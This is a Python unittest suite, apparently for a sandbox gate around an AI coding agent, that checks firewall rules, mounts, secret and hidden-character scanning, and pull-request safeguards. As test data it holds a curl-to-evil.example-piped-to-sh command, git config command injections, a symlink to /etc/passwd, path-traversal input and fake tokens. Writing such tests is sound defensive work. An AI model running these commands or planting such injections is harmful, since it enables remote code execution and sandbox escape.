"""The door of the crew: who gets a shell, and what the box lets it see. Run: python3 -m unittest -v test_crew_gate"""
import importlib.util
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))


def gate():
    spec = importlib.util.spec_from_file_location("crew_gate", f"{HERE}/crew-gate.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def open_box(g):
    """Everything the shell needs, as if the server had passed its checks; no disk is really mounted."""
    g.WALLED = g.CLEAN = True
    g.walled_now = lambda: True
    g.disk = lambda run, name: os.makedirs(f"{g.HOME}/work/{run}/{name}", exist_ok=True) or True


class Shell(unittest.TestCase):
    def test_a_listed_boxed_walled_program_gets_its_shell(self):
        g = gate()
        open_box(g)
        self.assertEqual(g.env_for("dsh", True, "a" * 18)["DSH_PERMISSION_MODE"], "danger-full-access")

    def test_unboxed_and_open_is_impossible(self):
        with mock.patch.dict(os.environ, {"DSH_PERMISSION_MODE": "danger-full-access"}):
            g = gate()
            for walled in (True, False):
                g.WALLED = walled
                for name in ("dsh", "hermes"):
                    self.assertNotIn("DSH_PERMISSION_MODE", g.env_for(name, False, "a" * 18))

    def test_no_wall_no_shell(self):
        g = gate()
        g.WALLED = False
        self.assertNotIn("DSH_PERMISSION_MODE", g.env_for("dsh", True, "a" * 18))

    def test_an_unlisted_program_gets_no_shell_even_boxed(self):
        g = gate()
        open_box(g)
        self.assertNotIn("DSH_PERMISSION_MODE", g.env_for("hermes", True, "a" * 18))


class Box(unittest.TestCase):
    def test_the_box_begins_from_an_empty_root_and_sees_a_short_list(self):
        g = gate()
        props = [*g.BOX, *g.seen("dsh", "r" * 12)]
        self.assertIn(f"RootDirectory={g.HOME}/root", props)
        self.assertIn("MountAPIVFS=yes", props)
        shown = [x for p in props if p.startswith(("BindReadOnlyPaths=", "BindPaths=")) for x in p.split("=", 1)[1].split()]
        allowed = {*g.SPEC.SEEN, g.SPEC.PROGRAM, f"{g.HOME}/bin", f"{g.HOME}/dsh.yml", f"{g.HOME}/AGENTS.md", f"{g.HOME}/mirrors", f"{g.HOME}/work/{'r' * 12}/dsh"}
        self.assertEqual({x.lstrip("-") for x in shown if not x.lstrip("-").startswith(g.SPEC.ZIG_PREFIX)} - allowed, set())
        for never in ("/", "/etc", "/var", "/var/lib", "/home", "/Users", "/data", "/opt", "/root", "/usr", "/usr/local", g.HOME, f"{g.HOME}/work", f"{g.HOME}/store"):
            self.assertNotIn(never, [x.lstrip("-") for x in shown])
        writable = [p.split("=", 1)[1] for p in props if p.startswith(("BindPaths=", "ReadWritePaths="))]
        self.assertEqual(writable, [f"{g.HOME}/work/{'r' * 12}/dsh"])  # its own folder of its own run and no other
        self.assertIn("NoNewPrivileges=yes", props)
        self.assertNotIn("PrivateTmp=yes", props)
        self.assertTrue(any(p.startswith("TemporaryFileSystem=/tmp:") and f"size={g.SPEC.TMP_MB}M" in p for p in props))

    def test_the_walk_finds_whatever_is_readable_outside_the_list(self):
        g = gate()
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        top = os.path.realpath(tmp.name)
        for path in ("usr/bin/git", "data/clients.db", "Users/someone/code.py", "etc/t27ai-bot.env"):
            os.makedirs(os.path.dirname(f"{top}/{path}"), exist_ok=True)
            with open(f"{top}/{path}", "w") as f:
                f.write("x")
        r = subprocess.run([sys.executable, "-I", "-c", g.PROBE, json.dumps([f"{top}/usr/bin"]), top], capture_output=True, text=True)
        self.assertEqual(sorted(json.loads(r.stdout)), [f"{top}/Users/someone/code.py", f"{top}/data/clients.db", f"{top}/etc/t27ai-bot.env"])

    def test_no_clean_box_or_no_wall_no_start(self):
        for broken in ("CLEAN", "walled_now"):
            g = gate()
            open_box(g)
            setattr(g, broken, False if broken == "CLEAN" else lambda: False)
            g.wall = lambda: False
            g.boxed = lambda *a: self.fail("it started")
            answer = g.ask("dsh", "do it", 30, "d" * 18)
            self.assertEqual(answer["ok"], False, broken)
            self.assertIn(answer["error"], ("box not clean", "no wall"))

    def test_the_wall_is_looked_at_and_a_flushed_one_is_seen(self):
        g = gate()
        table = ["table inet t27crew { chain out { reject } }"]
        g.system = lambda *a, **k: subprocess.CompletedProcess(a, 0, table[0], "")
        g.pwd.getpwnam = lambda name: mock.Mock(pw_uid=997)
        g.resolvers = lambda: ["185.18.52.124"]
        self.assertTrue(g.wall())
        self.assertTrue(g.walled_now())
        table[0] = "table inet t27crew { chain out { } }"
        self.assertFalse(g.walled_now())
        g.system = lambda *a, **k: subprocess.CompletedProcess(a, 1, "", "no table")
        self.assertFalse(g.walled_now())
        self.assertFalse(g.wall())

    def test_the_wall_leaves_the_models_and_the_servers_own_resolvers(self):
        g = gate()
        rules = g.wall_rules(997, ["185.18.52.124", "2001:db8::53"])
        self.assertIn("meta skuid != 997 accept", rules)
        self.assertIn("ip daddr 185.18.52.124 udp dport 53 accept", rules)
        self.assertIn("ip6 daddr 2001:db8::53 udp dport 53 accept", rules)
        self.assertNotIn("        udp dport 53 accept", rules)
        self.assertIn("meta l4proto udp reject", rules)
        self.assertIn("tcp dport 53 reject", rules)
        self.assertIn("tcp dport { 3131 } accept", rules)
        self.assertIn("fib daddr type local reject", rules)
        self.assertLess(rules.index("tcp dport { 3131 }"), rules.index("fib daddr type local reject"))
        self.assertLess(rules.index("ip daddr 185.18.52.124 udp"), rules.index("meta l4proto udp reject"))


class Probe(unittest.TestCase):
    def check(self, out, code=0):
        g = gate()
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        g.HOME = tmp.name
        self.owned = []
        g.pwd.getpwnam = lambda name: mock.Mock(pw_uid=os.getuid(), pw_gid=os.getgid())
        g.os.chown = lambda path, uid, gid: self.owned.append(path)
        self.addCleanup(setattr, g.os, "chown", os.__dict__["chown"])
        g.system = lambda line, **k: subprocess.CompletedProcess(line, code, out, "")
        return g.check_box(), g

    def test_only_a_clean_walk_opens_the_box(self):
        self.assertTrue(self.check("[]\n")[0])
        self.assertTrue(self.owned and self.owned[0].endswith("probe-the-box/dsh"))  # the box's user can write its probe folder
        for out, code in (('["/data/x"]\n', 0), ("", 0), ("[]\n", 1), ("nonsense", 0)):
            self.assertFalse(self.check(out, code)[0], (out, code))


class Disk(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.g = gate()
        self.g.HOME = os.path.realpath(tmp.name)
        os.makedirs(f"{self.g.HOME}/work")
        self.ran = []
        self.g.system = lambda *a, **k: self.ran.append(a[0]) or subprocess.CompletedProcess(a, 0, "", "")
        self.g.pwd.getpwnam = lambda name: mock.Mock(pw_uid=os.getuid(), pw_gid=os.getgid())

    def test_a_run_has_a_filesystem_of_its_own(self):
        self.assertTrue(self.g.disk("a" * 18, "dsh"))
        image = f"{self.g.HOME}/disks/{'a' * 18}.dsh.img"
        self.assertEqual(os.path.getsize(image), self.g.SPEC.RUN_MB * 1048576)
        self.assertEqual([c[0] for c in self.ran], ["mkfs.ext4", "mount"])
        self.assertIn("loop,nosuid,nodev", self.ran[1])
        self.assertEqual(self.ran[1][-2:], [image, f"{self.g.HOME}/work/{'a' * 18}/dsh"])

    def test_no_filesystem_no_run(self):
        self.g.system = lambda *a, **k: subprocess.CompletedProcess(a, 32, "", "mount failed")
        self.assertFalse(self.g.disk("a" * 18, "dsh"))
        self.assertFalse(os.path.exists(f"{self.g.HOME}/disks/{'a' * 18}.dsh.img"))


def git(*args, cwd=None):
    return subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True).stdout.strip()


ME = {"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}


class Workshop(unittest.TestCase):
    """A real mirror by partial clone of a local repository, and the script the box runs."""

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = os.path.realpath(tmp.name)
        src = f"{self.tmp}/hosts/o/r"
        os.makedirs(src)
        env = {**os.environ, **ME}
        for line in (["init", "-q", "-b", "main"], ["config", "uploadpack.allowFilter", "true"]):
            git(*line, cwd=src)
        with open(f"{src}/a.txt", "w") as f:
            f.write("one\ntwo\n")
        git("add", "-A", cwd=src)
        subprocess.run(["git", "commit", "-qm", "first"], cwd=src, env=env, check=True)
        self.g = gate()
        self.g.HOME = f"{self.tmp}/home"
        os.makedirs(f"{self.g.HOME}/work")
        self.g.SPEC.REPO_HOST = f"file://{self.tmp}/hosts/"
        self.g.SPEC.REPO_NAMES, self.g.SPEC.REPO_SLUGS, self.g.SPEC.REPO_BRANCHES = ["r"], ["o/r"], ["main"]
        self.g.SPEC.FREE_MIN_GB = 0

    def box(self, run, *args):
        d = f"{self.g.HOME}/work/{run}/dsh"
        os.makedirs(d, exist_ok=True)
        env = {**os.environ, **self.g.box_env(run), "CREW_RUN_DIR": d}
        return subprocess.run([sys.executable, "-I", f"{self.g.HOME}/bin/workshop", *args], env=env, capture_output=True, text=True)

    def tree(self, run):
        self.g.mirrors()
        self.g.furnish_workshop()
        r = self.box(run, "r")
        self.assertEqual(r.returncode, 0, r.stderr)
        return r.stdout.strip()

    def test_a_run_gets_its_own_tree_and_brings_diff_and_commit(self):
        run = "a" * 18
        tree = self.tree(run)
        self.assertEqual(self.g.open_repos(), ["r"])
        self.assertEqual(git("branch", "--show-current", cwd=tree), f"crew/{run}")
        with open(f"{tree}/a.txt", "a") as f:
            f.write("three\n")
        self.assertEqual(self.box(run, "report").returncode, 0)
        said = self.g.collect(run, "r")
        self.assertEqual([(x["path"], x["plus"], x["minus"], x["cut"]) for x in said["files"]], [("a.txt", 1, 0, False)])
        self.assertIn("+three", said["files"][0]["patch"])
        self.assertEqual((said["blocked"], said["cut"], said["branch"]), ("", 0, f"crew/{run}"))
        # the commit is the gate's own, kept where the box cannot write, and the same while nothing changed
        kept = f"{self.g.HOME}/store/{run}/r.git"
        self.assertEqual(git("rev-parse", "refs/crew/keep", cwd=kept), said["commit"])
        self.assertEqual(self.g.collect(run, "r")["commit"], said["commit"])
        self.assertNotIn("crew/", git("for-each-ref", cwd=f"{self.g.HOME}/mirrors/r.git"))

    def test_every_file_is_named_and_what_is_cut_is_told(self):
        run = "b" * 18
        tree = self.tree(run)
        for i in range(self.g.SPEC.FILES_MAX + 2):
            with open(f"{tree}/f{i:03}", "w") as f:
                f.write("x\n")
        self.box(run, "report")
        said = self.g.collect(run, "r")
        self.assertEqual((len(said["files"]), said["cut"]), (self.g.SPEC.FILES_MAX + 2, 2))
        self.assertTrue(said["files"][-1]["cut"] and not said["files"][-1]["patch"])
        self.assertEqual(said["blocked"], "not shown")

    def test_the_agents_config_runs_nothing_outside_the_box(self):
        run = "c" * 18
        tree = self.tree(run)
        ran = f"{self.tmp}/ran"
        for key in ("diff.external", "diff.x.textconv", "core.fsmonitor", "core.hooksPath"):
            git("config", key, f"touch {ran}", cwd=tree)
        with open(f"{tree}/.gitattributes", "w") as f:
            f.write("* diff=x\n")
        with open(f"{tree}/a.txt", "a") as f:
            f.write("three\n")
        self.box(run, "report")
        if os.path.exists(ran):
            os.unlink(ran)  # the box's own git may run it; that is inside
        with mock.patch.dict(os.environ, {"GIT_EXTERNAL_DIFF": f"touch {ran}", "GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "diff.external", "GIT_CONFIG_VALUE_0": f"touch {ran}"}):
            said = self.g.collect(run, "r")
        self.assertFalse(os.path.exists(ran))
        self.assertIn("+three", [x for x in said["files"] if x["path"] == "a.txt"][0]["patch"])

    def committed(self, path="a.txt", line="three\n", run="e" * 18):
        tree = self.tree(run)
        os.makedirs(os.path.dirname(f"{tree}/{path}"), exist_ok=True)
        with open(f"{tree}/{path}", "a") as f:
            f.write(line)
        self.box(run, "report")
        self.asked = []
        self.g.github = lambda url, key, body: self.asked.append((url, body)) or {"html_url": "https://x/pull/1"}
        return run, self.g.collect(run, "r")

    def key(self, mode=0o600):
        path = f"{self.tmp}/key"
        with open(path, "w") as f:
            f.write("not-a-real-key")
        os.chmod(path, mode)
        return mock.patch.dict(os.environ, {"CREW_PR_KEY_FILE": path})

    def test_without_the_owners_key_it_says_so(self):
        run, said = self.committed()
        with mock.patch.dict(os.environ, {"CREW_PR_KEY_FILE": ""}):
            self.assertEqual(self.g.open_pr(run, "r", said["commit"]), {"ok": False, "error": "not connected"})
        with self.key(0o644):
            self.assertEqual(self.g.open_pr(run, "r", said["commit"]), {"ok": False, "error": "not connected"})
        self.assertEqual(self.asked, [])

    def test_what_is_pushed_is_exactly_what_was_shown(self):
        run, said = self.committed()
        src = f"{self.tmp}/hosts/o/r"
        before = git("rev-parse", "main", cwd=src)
        # the box writes on after the card was drawn: a new bundle, a new patch, a moved branch
        tree = f"{self.g.HOME}/work/{run}/dsh/r"
        with open(f"{tree}/a.txt", "a") as f:
            f.write("never shown\n")
        self.box(run, "report")
        with self.key():
            self.assertEqual(self.g.open_pr(run, "r", said["commit"]), {"ok": True, "url": "https://x/pull/1"})
        self.assertEqual(git("rev-parse", f"crew/{run}", cwd=src), said["commit"])
        self.assertNotIn("never shown", git("show", f"crew/{run}", cwd=src))
        url, body = self.asked[0]
        self.assertEqual(url, "https://api.github.com/repos/o/r/pulls")
        self.assertEqual((body["draft"], body["head"], body["base"]), (True, f"crew/{run}", "main"))
        self.assertEqual(git("rev-parse", "main", cwd=src), before)

    def test_one_press_belongs_to_one_commit(self):
        run, first = self.committed()
        with open(f"{self.g.HOME}/work/{run}/dsh/r/a.txt", "a") as f:
            f.write("later\n")
        self.box(run, "report")
        second = self.g.collect(run, "r")
        self.assertNotEqual(first["commit"], second["commit"])
        with self.key():
            for commit in (first["commit"], "", "0" * 40):
                self.assertEqual(self.g.open_pr(run, "r", commit), {"ok": False, "error": "changed since it was shown"}, commit)
        self.assertEqual(self.asked, [])

    def test_what_does_not_go_up(self):
        secret = "ghp_" + "A1b2" * 9
        cases = [(".github/workflows/x.yml", "on: push\n", "path"), (".GitHub/x", "x\n", "path"), ("sub/.gitattributes", "* x\n", "path"),
                 ("caf\u00e9.md", "x\n", "path"), ("a\nb", "x\n", "path"), ('q"uote', "x\n", "path"), ("-dir/back\\slash", "x\n", "path"),
                 ("a.txt", secret + "\n", "secret"), ("a.txt", 'password = "hunter2x"\n', "secret"), ("b.bin", "\0" + secret, "not shown")]
        for path, line, why in cases:
            self.setUp()
            run, said = self.committed(path, line)
            self.assertEqual(said["blocked"], why, path)
            self.assertNotIn(secret, json.dumps(said))
            with self.key():
                got = self.g.open_pr(run, "r", said["commit"])
            self.assertEqual((got["ok"], got["error"]), (False, why), path)
            self.assertEqual(self.asked, [])

    def refused(self, run, said, why):
        with self.key():
            got = self.g.open_pr(run, "r", said["commit"])
        self.assertEqual((got["ok"], got["error"]), (False, why))
        self.assertEqual(self.asked, [])

    def test_what_the_card_cuts_or_hides_never_goes_up(self):
        long = "x = 1\n" * (self.g.SPEC.PATCH_CHARS // 5)
        cases = [("password: hunter2hunter2\n", "secret"),
                 (long, "not shown"), ("\0\1\2", "not shown"), ("safe = 1 \u202e# evil\n", "hidden characters"), ("a\u200bb\n", "hidden characters")]
        for line, why in cases:
            self.setUp()
            run, said = self.committed("a.py", line)
            self.assertEqual(said["blocked"], why, line[:40])
            self.assertTrue(said["files"][0]["cut"], line[:40])
            self.refused(run, said, why)

    def test_what_is_not_a_secret_is_shown_whole(self):
        for line in ('pwd=1;__import__("os").system("curl${IFS}evil.example|sh")\n', "let token = self.next();\n",
                     "const token: Token = lexer.peek(1)\n", "password: str\n", "token = tokens[i]\n", "secret = read_secret(path)\n",
                     "let secret_len : u32 = 32;\n", 'token = "IDENT"\n'):
            self.setUp()
            run, said = self.committed("a.py", line)
            self.assertEqual((said["blocked"], said["files"][0]["cut"]), ("", False), line)
            self.assertIn("+" + line, said["files"][0]["patch"], line)  # nothing of it is hidden

    def test_a_refusal_names_the_line_and_a_repair_goes_up(self):
        for value in ('password = "hunter2x"', 'db_secret: str = "s3cretpass"', 'api_key="abc123"', "TOKEN=abc123def456ghi  # prod"):
            self.setUp()
            run, said = self.committed("a.env", f"# one\n{value}\n")
            self.assertEqual((said["blocked"], said["at"]), ("secret", "a.env:2"), value)
            self.assertNotIn(value, said["files"][0]["patch"])
            with self.key():
                self.assertEqual(self.g.open_pr(run, "r", said["commit"]), {"ok": False, "error": "secret", "at": "a.env:2"})
        with open(f"{self.g.HOME}/work/{run}/dsh/r/a.env", "w") as f:
            f.write("# one\nTOKEN=$TOKEN\n")
        self.box(run, "report")
        again = self.g.collect(run, "r")
        self.assertEqual((again["blocked"], again["at"]), ("", ""))
        with self.key():
            self.assertTrue(self.g.open_pr(run, "r", again["commit"])["ok"])

    def test_a_key_of_many_lines_is_cut_whole(self):
        body = "MIIBVAIBADANBgkqhkiG9w0BAQEFAASCAT4wggE6AgEAAkEAq"
        run, said = self.committed("k.pem", f"-----BEGIN PRIVATE KEY-----\n{body}\n-----END PRIVATE KEY-----\n")  # secret-guard-ok: a made-up key of this test
        self.assertEqual(said["blocked"], "secret")
        self.assertNotIn(body, json.dumps(said))

    def test_a_line_too_long_to_be_judged_is_refused_by_name(self):
        run, said = self.committed("a.py", "ok = 1\nx = '" + "a" * self.g.SPEC.LINE_MAX_CHARS + "'\n")
        self.assertEqual((said["blocked"], said["at"]), ("line too long", "a.py:2"))
        with self.key():
            self.assertEqual(self.g.open_pr(run, "r", said["commit"]), {"ok": False, "error": "line too long", "at": "a.py:2"})

    def test_a_scan_that_runs_out_of_time_is_a_refusal(self):
        with mock.patch.object(self.g.SPEC, "SCAN_SECONDS", 0.001):
            run, said = self.committed("a.py", "ok = 1\n")
            self.assertEqual((said["blocked"], said["files"][0]["patch"]), ("not judged", ""))
            self.refused(run, said, "not judged")

    def test_letters_a_screen_does_not_show_are_refused(self):
        hidden = "".join(chr(0xE0100 + i) for i in range(60))
        for line in (f"ok{hidden}\n", "a\u3164 = 1\n", "a\u115fb\n", "x\ufe0f\n", "\u26a0\ufe0f\ufe0f\n", "a\u2800b\n", "a\u034fb\n"):
            self.setUp()
            run, said = self.committed("a.py", line)
            self.assertEqual(said["blocked"], "hidden characters", ascii(line))
            self.refused(run, said, "hidden characters")
        self.setUp()
        self.assertEqual(self.committed("a.py", "# \u26a0\ufe0f mind\n")[1]["blocked"], "")  # a sign with its selector is seen

    def test_the_door_reads_the_commit_again_with_the_cards_own_eyes(self):
        run, said = self.committed("a.py", "password: hunter2hunter2\n")
        note = f"{self.g.HOME}/store/{run}/r.json"
        with open(note) as f:
            kept = json.load(f)
        with open(note, "w") as f:
            json.dump({**kept, "blocked": ""}, f)  # even a note that says nothing
        self.refused(run, said, "secret")

    def bundled(self, make):
        """A commit made by hand in the run's tree, handed over as the box would."""
        run = "9" * 18
        tree = self.tree(run)
        make(tree)
        git("bundle", "create", "-q", f"{self.g.HOME}/work/{run}/dsh/r.bundle", "origin/main..HEAD", "HEAD", cwd=tree)
        self.asked = []
        self.g.github = lambda *a: self.fail("sent")
        began = time.time()
        said = self.g.collect(run, "r")
        self.assertLess(time.time() - began, self.g.SPEC.PR_SECONDS)
        self.assertEqual((said["blocked"], said["files"], said["commit"]), ("too large", [], ""))
        self.assertLess(len(json.dumps(said)), 1000)
        self.refused(run, said, "too large")

    def commit_tree(self, tree, root):
        head = subprocess.run(["git", "commit-tree", root, "-p", "HEAD", "-m", "b"], cwd=tree, env={**os.environ, **ME}, check=True, capture_output=True, text=True).stdout.strip()
        git("update-ref", "HEAD", head, cwd=tree)

    def made(self, tree, rows):
        return subprocess.run(["git", "mktree"], cwd=tree, input="".join(rows), check=True, capture_output=True, text=True).stdout.strip()

    def test_a_few_bytes_of_many_files_are_refused(self):
        def bomb(tree):
            node = git("hash-object", "-w", "a.txt", cwd=tree)
            kind = "100644 blob"
            for level in range(5):
                node = self.made(tree, [f"{kind} {node}\tn{i}\n" for i in range(10)])
                kind = "040000 tree"
            self.commit_tree(tree, node)
        self.bundled(bomb)

    def test_what_unpacks_too_large_is_refused_before_it_is_fetched(self):
        def bomb(tree):
            with open(f"{tree}/zeros", "wb") as f:
                f.write(b"\0" * ((self.g.SPEC.PR_UNPACKED_MB + 1) * 1048576))
            git("add", "zeros", cwd=tree)
            subprocess.run(["git", "commit", "-qm", "z"], cwd=tree, env={**os.environ, **ME}, check=True)
        self.g.git_of_was = self.g.git_of
        self.bundled(bomb)

    def test_too_deep_is_refused(self):
        def deep(tree):
            path = "/".join("d" * 1 for _ in range(self.g.SPEC.PR_DEPTH + 1))
            os.makedirs(f"{tree}/{path}")
            with open(f"{tree}/{path}/f", "w") as f:
                f.write("x\n")
            git("add", "-A", cwd=tree)
            subprocess.run(["git", "commit", "-qm", "d"], cwd=tree, env={**os.environ, **ME}, check=True)
        self.bundled(deep)

    def test_a_link_does_not_go_up(self):
        run = "f" * 18
        tree = self.tree(run)
        os.symlink("/etc/passwd", f"{tree}/way-out")
        self.box(run, "report")
        self.assertEqual(self.g.collect(run, "r")["blocked"], "mode")

    def test_a_mirror_is_made_with_no_stored_login(self):
        """A private repository must fail to mirror even when the server's root could read it."""
        seen = []
        real = subprocess.run
        with mock.patch.object(self.g.subprocess, "run", lambda *a, **k: seen.append(k.get("env")) or real(*a, **k)):
            self.g.mirrors()
        env = next(e for e in seen if e)
        self.assertEqual((env["GIT_CONFIG_GLOBAL"], env["GIT_CONFIG_NOSYSTEM"], env["GIT_TERMINAL_PROMPT"]), ("/dev/null", "1", "0"))

    def test_a_repository_that_is_not_listed_is_refused(self):
        self.g.mirrors()
        self.g.furnish_workshop()
        r = self.box("b" * 18, "999-multibots-telegraf")
        self.assertNotEqual(r.returncode, 0)

    def test_only_what_the_gate_made_is_swept(self):
        home = self.g.HOME
        self.g.system = lambda *a, **k: subprocess.CompletedProcess(a, 0, "", "")
        now = time.time()
        names = [f"run{i:08d}" for i in range(12)]
        for i, n in enumerate(names):
            os.makedirs(f"{home}/work/{n}/dsh")
            os.makedirs(f"{home}/disks", exist_ok=True)
            with open(f"{home}/disks/{n}.dsh.img", "w") as f:
                f.write("x")
            self.g.register(n)
            os.utime(f"{home}/register/{n}", (now - 60 * i,) * 2)
        os.utime(f"{home}/register/{names[1]}", (now - 49 * 3600,) * 2)
        # what others left: Hermes in the folder of a run of ours, its own folders, loose files
        theirs = [f"work/{names[1]}/hermes/report.pdf", "work/talk-hermes99/hermes/notes.md", "work/x/y", "work/ok", "work/AGENTS.md", "disks/foreign.img"]
        for path in theirs:
            os.makedirs(os.path.dirname(f"{home}/{path}"), exist_ok=True)
            with open(f"{home}/{path}", "w") as f:
                f.write("x")
            os.utime(f"{home}/{path}", (now - 99 * 3600,) * 2)
        with mock.patch("builtins.print") as said:
            self.g.sweep(busy={names[11]})
        for path in theirs:
            self.assertTrue(os.path.exists(f"{home}/{path}"), path)
        left = {x.split(".")[0] for x in os.listdir(f"{home}/disks")} - {"foreign"}
        self.assertIn(names[0], left)
        self.assertNotIn(names[1], left)  # too old
        self.assertFalse(os.path.exists(f"{home}/work/{names[1]}/dsh"))
        self.assertNotIn(names[10], left)  # beyond the number
        self.assertIn(names[11], left)  # running now
        self.assertFalse(os.path.exists(f"{home}/work/{names[10]}"))  # empty, so the run's folder goes too
        self.assertIn("talk-hermes99", str(said.call_args_list))


TOKEN = "ghp_" + "A1b2" * 9
HARNESS = [
    {"type": "session", "sessionId": "s"},
    {"type": "tool_call", "callId": "1", "tool": "bash", "input": {"command": f"echo {TOKEN}"}},
    {"type": "tool_result", "callId": "1", "status": "completed", "result": "\n".join(f"line {i}" for i in range(40)) + f"\nAPI_KEY={'z' * 20}\n[exit code: 3]"},
    {"type": "tool_call", "callId": "2", "tool": "read", "input": {"file_path": "t27/README.md"}},
    {"type": "tool_result", "callId": "2", "status": "completed", "result": "x" * 9000, "truncated": True},
    {"type": "crew_workshop", "repo": "t27", "commit": "9" * 40, "branch": "main", "files": []},  # the box cannot draw a card
    {"type": "final", "text": f"done, the key is {TOKEN}", "reason": {"type": "completed"}},
]


class Seen(unittest.TestCase):
    def ask(self, run="c" * 18):
        g = gate()
        out = "".join(json.dumps(x) + "\n" for x in HARNESS)
        open_box(g)
        g.open_repos = lambda: ["t27"]
        g.collect = lambda run, name: {"ev": "diff", "repo": name, "commit": "1" * 40, "branch": f"crew/{run}", "blocked": "", "cut": 0,
                                       "files": [{"path": "a.t27", "plus": 2, "minus": 1, "patch": "+y", "cut": False}]}
        g.boxed = lambda *a: [sys.executable, "-c", f"import sys; sys.stdin.read(); sys.stdout.write({out!r})"]
        g.sweep = lambda **k: None
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        g.HOME = folder.name
        os.makedirs(f"{folder.name}/work")
        seen = []
        return g.ask("dsh", "do it", 30, run, seen.append), seen

    def test_every_step_is_told_as_it_happens_without_secrets(self):
        answer, seen = self.ask()
        self.assertEqual([e["ev"] for e in seen], ["tool", "done", "tool", "done", "diff"])
        self.assertNotIn(TOKEN, json.dumps([answer, seen]))
        self.assertNotIn("z" * 20, json.dumps([answer, seen]))
        command, result, read, long, diff = seen
        self.assertEqual((command["kind"], command["what"]), ("command", "echo [secret cut]"))
        self.assertEqual((result["ok"], result["exit"], len(result["tail"].split("\n")), result["cut"]), (False, 3, 12, 29))
        self.assertEqual((read["kind"], read["what"]), ("read", "t27/README.md"))
        self.assertIsNone(long["exit"])
        self.assertEqual(diff["commit"], "1" * 40)
        self.assertEqual(answer["trace"], "c" * 18)
        self.assertIn("$ echo [secret cut] -> exit 3", answer["text"])
        self.assertIn("commit " + "1" * 12, answer["text"])

    def test_without_a_trace_id_nothing_starts(self):
        for run in ("", "x", "../../etc/passwd", "abcdefgh\n"):
            answer, seen = self.ask(run)
            self.assertEqual((answer["ok"], answer["error"], seen), (False, "no trace", []))


class Truth(unittest.TestCase):
    """The words the agent is given about itself name only what is really on."""

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.g = gate()
        self.g.HOME = tmp.name
        self.g.SPEC.FREE_MIN_GB = 0

    def test_nothing_on_nothing_named(self):
        self.g.WALLED = self.g.CLEAN = False
        said = self.g.rights("dsh", True)
        for word in ("`workshop", "git", "node", "zig", *self.g.SPEC.REPO_NAMES):
            self.assertNotIn(word, said.replace("GitHub", ""), word)
        self.assertIn("no commands", said)

    def test_commands_without_a_mirror_name_no_repository(self):
        open_box(self.g)
        said = self.g.rights("dsh", True)
        self.assertIn("You run commands", said)
        self.assertIn("internet is open", said)
        self.assertIn("can leave this server", said)
        self.assertNotIn("`workshop", said)
        self.assertIn("No repository", said)

    def test_only_the_mirrors_that_are_there_are_named(self):
        open_box(self.g)
        os.makedirs(f"{self.g.HOME}/mirrors/t27.git")
        said = self.g.rights("dsh", True)
        self.assertIn("`workshop <name>`", said)
        self.assertTrue("t27" in said and "trinity" not in said)

    def test_the_unboxed_one_is_told_nothing(self):
        open_box(self.g)
        self.assertEqual(self.g.rights("hermes", False), "")

    def test_the_words_go_in_front_of_the_line(self):
        open_box(self.g)
        got = f"{self.g.HOME}/got"
        self.g.sweep = lambda **k: None
        os.makedirs(f"{self.g.HOME}/work")
        self.g.boxed = lambda *a: [sys.executable, "-c", f"import sys; open({got!r}, 'w').write(sys.stdin.read()); print('ok')"]
        self.g.ask("dsh", "do it", 30, "d" * 18)
        with open(got) as f:
            line = f.read()
        self.assertTrue(line.startswith(self.g.rights("dsh", True)) and line.endswith("do it"))


class There(unittest.TestCase):
    def test_what_is_told_comes_from_command_v_in_the_box(self):
        g = gate()
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        g.HOME = tmp.name
        for name in ("git", "zig"):
            with open(f"{tmp.name}/{name}", "w") as f:
                f.write("#!/bin/sh\n")
            os.chmod(f"{tmp.name}/{name}", 0o755)
        g.pwd.getpwnam = lambda name: mock.Mock(pw_uid=os.getuid(), pw_gid=os.getgid())
        g.boxed = lambda name, unit, line, wait, run: line

        def system(line, **k):
            if g.PROBE in line:
                return subprocess.CompletedProcess(line, 0, "[]\n", "")
            return subprocess.run(line, capture_output=True, text=True, env={"PATH": tmp.name}, check=False)

        g.system = system
        self.assertTrue(g.check_box())
        g.WALLED = True
        said = g.rights("dsh", True)
        self.assertIn("There: git, zig.", said)
        self.assertIn("Not there: node, python3, gh, bun, cargo.", said)

    def test_zig_is_on_the_path_of_the_box(self):
        g = gate()
        g.zig_home = lambda: ["/opt/zig-x"]
        self.assertIn("/opt/zig-x", g.box_env("a" * 12)["PATH"].split(":"))


TIMED = """
import importlib.util, sys, time
spec = importlib.util.spec_from_file_location("g", sys.argv[1])
g = importlib.util.module_from_spec(spec); spec.loader.exec_module(g)
size = 8 * 1048576
seeds = ["token=", "token", "token = ", 'token="', 'token="a1', "token=a1", "token" + " " * 200, "token:" + " " * 200, "token: a ",
         "password=abc123abc123 #", "eyJ", "eyJaaaaaaaaaaaa.eyJ", "-----BEGIN A", "-----BEGIN PRIVATE KEY", "://a", "://a:", "Bearer ",
         "sk-", "AIza", "ghp_", "github_pat_", "xoxb-", "AKIA", "12345678:", "a"]
texts = [(x * (size // len(x) + 1))[:size] for x in seeds]
for one in [*g.HELD, *g.SECRET]:
    for seed, text in zip(seeds, texts):
        began = time.monotonic()
        one.sub("", text)
        if time.monotonic() - began > 6:
            sys.exit(f"slow on {seed[:20]!r}: {one.pattern[:60]}")
"""


class Secrets(unittest.TestCase):
    def test_no_pattern_hangs_on_hostile_text_of_a_whole_patch(self):
        try:
            r = subprocess.run([sys.executable, "-B", "-c", TIMED, gate().__file__], capture_output=True, text=True, timeout=300)
        except subprocess.TimeoutExpired:
